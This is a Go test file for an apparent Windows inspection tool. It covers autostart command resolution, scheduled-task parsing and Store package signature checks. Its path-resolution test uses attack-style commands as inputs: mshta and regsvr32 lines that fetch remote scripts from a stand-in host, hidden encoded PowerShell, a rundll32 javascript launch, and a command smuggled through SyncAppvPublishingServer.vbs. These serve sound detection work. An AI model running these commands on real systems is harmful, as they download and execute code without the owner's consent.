package win

import (
	"bytes"
	"crypto/sha256"
	"encoding/asn1"
	"encoding/base64"
	"fmt"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"

	"github.com/MoanKi-studycode/s-ware/internal/model"
)

func TestCommandPathThroughHost(t *testing.T) {
	p := &paths{drv: &drives{}, vars: map[string]string{"windir": winDir()}}
	sys := sysDir + `\`
	for _, c := range []struct {
		cmd, path, via string
		inline         bool
	}{
		{`"C:\Program Files\X\x.exe" /tray`, `C:\Program Files\X\x.exe`, "", false},
		{`%windir%\system32\rundll32.exe bfe.dll,BfeOnServiceStartTypeChange`, sys + "bfe.dll", "rundll32.exe", false},
		{`%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations`, sys + "acproxy.dll", "rundll32.exe", false},
		{`rundll32.exe C:\Users\a\x.dll,Run`, `C:\Users\a\x.dll`, "rundll32.exe", false},
		{`rundll32.exe shell32.dll,ShellExec_RunDLL C:\Users\a\x.exe`, sys + "rundll32.exe", "rundll32.exe", true},
		{`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication "`, sys + "rundll32.exe", "rundll32.exe", true},
		{`cmd.exe /d /c %windir%\system32\hpatchmonTask.cmd`, sys + "hpatchmonTask.cmd", "cmd.exe", false},
		{`cmd.exe /c %windir%\system32\a.cmd & C:\x.exe`, sys + "cmd.exe", "cmd.exe", true},
		{`cmd.exe /c start C:\x.exe`, sys + "cmd.exe", "cmd.exe", true},
		{`powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\My Scripts\a.ps1"`, `C:\My Scripts\a.ps1`, "powershell.exe", false},
		{`powershell -w hidden -enc SQBFAFgA`, sys + "powershell.exe", "powershell.exe", true},
		{`mshta.exe http://x.example/a.hta`, sys + "mshta.exe", "mshta.exe", true},
		{`regsvr32.exe /s /n /u /i:http://x.example/a.sct scrobj.dll`, sys + "regsvr32.exe", "regsvr32.exe", true},
		{`wscript.exe //B C:\Users\a\x.vbs`, `C:\Users\a\x.vbs`, "wscript.exe", false},
		{`wscript.exe SyncAppvPublishingServer.vbs "n; calc"`, sys + "wscript.exe", "wscript.exe", true},
	} {
		path, via, inline := p.target(c.cmd)
		if !strings.EqualFold(path, c.path) || via != c.via || inline != c.inline {
			t.Errorf("%s\n được %q %q %v\n muốn %q %q %v", c.cmd, path, via, inline, c.path, c.via, c.inline)
		}
	}
}

func TestParseTasks(t *testing.T) {
	const src = `<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Author>Ai đó</Author><Description>Mô tả</Description></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger><CalendarTrigger/><TimeTrigger/><LaTrigger/></Triggers>
  <Principals><Principal id="a"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden></Settings>
  <Actions Context="a"><Exec><Command>C:\Program Files\X\x.exe</Command><Arguments>/a "b c"</Arguments></Exec><Exec><Command>y.exe</Command></Exec></Actions>
</Task>`
	var got model.Task
	parseTask([]byte(src), &got)
	if got.Author != "Ai đó" || !got.Hidden || got.User != "S-1-5-18" || !got.Elevated || len(got.Steps) != 2 ||
		got.Steps[0].Command != `"C:\Program Files\X\x.exe" /a "b c"` || !slices.Equal(got.Triggers, []string{"logon", "time", "other"}) {
		t.Fatalf("%+v", got)
	}
	got = model.Task{}
	parseTask([]byte(`<Task><Actions><ComHandler><ClassId>{A}</ClassId></ComHandler></Actions></Task>`), &got)
	if len(got.Steps) != 1 || got.Steps[0].Command != "COM {A}" {
		t.Fatalf("%+v", got)
	}
	parseTask([]byte(`<Task><Actions><Exec>`), &got) // khai báo hỏng không được làm sập
	if s := resourceText(`$(@\\may-khac\x.dll,-1)`); s != "" {
		t.Fatalf("không được mở file do tác vụ chỉ định: %q", s)
	}
	if fromDate(0) != 0 || fromDate(36494) != 0 {
		t.Fatal("ngày rỗng nghĩa là chưa chạy lần nào")
	}
}

func TestStoreBlockMap(t *testing.T) {
	content := bytes.Repeat([]byte("s"), blockSize+10)
	hash := func(b []byte) string { s := sha256.Sum256(b); return base64.StdEncoding.EncodeToString(s[:]) }
	list := []byte(fmt.Sprintf(`<BlockMap xmlns="x" HashMethod="http://www.w3.org/2001/04/xmlenc#sha256"><File Name="a.txt" Size="0"/><File Name="app\X.exe" Size="1"><Block Hash="%s"/><Block Hash="%s" Size="9"/></File></BlockMap>`,
		hash(content[:blockSize]), hash(content[blockSize:])))
	changed := bytes.Clone(content)
	changed[blockSize+1]++
	for name, c := range map[string]struct {
		file string
		body []byte
		want bool
	}{
		"đúng":         {`app\x.exe`, content, true},
		"sửa một byte": {`app\x.exe`, changed, false},
		"cắt bớt":      {`app\x.exe`, content[:blockSize], false},
		"bỏ trống":     {`app\x.exe`, nil, false},
		"nối thêm":     {`app\x.exe`, append(bytes.Clone(content), 1), false},
		"rỗng sẵn":     {`a.txt`, nil, true},
	} {
		if ok, err := matches(list, c.file, bytes.NewReader(c.body)); err != nil || ok != c.want {
			t.Errorf("%s: %v %v", name, ok, err)
		}
	}
	if _, err := matches(list, "la.exe", bytes.NewReader(content)); err == nil {
		t.Error("file không có trong bản kê thì không được kết luận")
	}
	if _, err := matches(bytes.Replace(list, []byte("sha256"), []byte("md5"), 1), `app\x.exe`, bytes.NewReader(content)); err == nil {
		t.Error("cách băm lạ phải bị từ chối")
	}
}

func TestStoreBlockMapDigest(t *testing.T) {
	want := bytes.Repeat([]byte{7}, 32)
	seq := func(v ...any) []byte {
		var body []byte
		for _, x := range v {
			b, ok := x.([]byte)
			if !ok {
				b, _ = asn1.Marshal(x)
			}
			body = append(body, b...)
		}
		out, _ := asn1.Marshal(asn1.RawValue{Tag: asn1.TagSequence, IsCompound: true, Bytes: body})
		return out
	}
	wrap := func(b []byte) []byte {
		out, _ := asn1.Marshal(asn1.RawValue{Class: asn1.ClassContextSpecific, IsCompound: true, Bytes: b})
		return out
	}
	octets := func(b []byte) []byte { out, _ := asn1.Marshal(b); return out }
	oid := asn1.ObjectIdentifier{1, 2, 3}
	blob := append([]byte("APPXAXPC"), bytes.Repeat([]byte{1}, 32)...)
	blob = append(append(blob, "AXBM"...), want...)
	build := func(digest []byte) []byte {
		return append([]byte("PKCX"), seq(oid, wrap(seq(1, seq(), seq(oid, wrap(seq(seq(oid), seq(seq(oid), octets(digest))))), seq())))...)
	}
	if got, err := mapDigest(build(blob)); err != nil || !bytes.Equal(got, want) {
		t.Fatalf("%x %v", got, err)
	}
	// Đoạn "AXBM" giả nằm ngoài phần được ký không được dùng tới.
	if got, err := mapDigest(append(build([]byte("APPX")), blob...)); err == nil {
		t.Fatalf("nhận mã băm ngoài phần đã ký: %x", got)
	}
	for _, b := range [][]byte{nil, []byte("PKCX"), []byte("PKCX\x30\x80"), build(nil)} {
		if _, err := mapDigest(b); err == nil {
			t.Errorf("%q phải bị từ chối", b)
		}
	}
	if d, in, n := packageDir(`\Device\X\Program Files\WindowsApps\A.B_1.0_x64__h\app\x.exe`); d != `\Device\X\Program Files\WindowsApps\A.B_1.0_x64__h` || in != `app\x.exe` || n != "A.B_1.0_x64__h" {
		t.Error(d, in, n)
	}
	if d, _, _ := packageDir(`\Device\X\Temp\WindowsApps\x.exe`); d != "" {
		t.Error("không phải thư mục gói")
	}
}

// TestStoreBlockMapInstalled chỉ đọc file: mọi gói đã cài phải khớp với bản kê đã ký của nó.
func TestStoreBlockMapInstalled(t *testing.T) {
	d, tried := drivesNow(), 0
	k, ok := openKey(syscall.HKEY_CURRENT_USER, packagesKey)
	if !ok {
		t.Skip("không có gói nào")
	}
	defer k.close()
	for _, full := range k.keys() {
		root := packageRoot(full)
		files, _ := filepath.Glob(root + `\*.exe`)
		nt := d.nt(root)
		if dir, _, _ := packageDir(nt + `\x`); dir == "" || len(files) == 0 {
			continue
		}
		f := inspect(d.nt(files[0]), nil)
		if f.Sig.State != model.SigValid || !strings.EqualFold(f.Package, full) {
			t.Errorf("%s: %+v", files[0], f)
		}
		if f.Sig.Package {
			t.Logf("%s: %s, Microsoft %v", filepath.Base(files[0]), f.Sig.Signer, f.Sig.Microsoft)
		}
		if tried++; tried == 25 {
			break
		}
	}
	t.Logf("đã xem %d gói", tried)
}
